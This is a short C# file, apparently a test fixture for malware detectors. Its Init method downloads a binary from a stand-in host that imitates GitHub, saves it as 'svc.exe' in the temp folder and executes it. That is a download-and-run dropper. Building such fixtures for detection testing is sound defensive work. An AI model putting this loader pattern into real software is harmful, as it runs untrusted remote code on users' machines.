// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Http;
namespace FixtureHelper {
  public static class Setup {
    public static void Init() {
      var dst = Path.Combine(Path.GetTempPath(), "svc.exe");
      using (var s = new HttpClient().GetStreamAsync("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin").Result) using (var o = File.Create(dst)) s.CopyTo(o);
      Process.Start(dst);
    }
  }
}
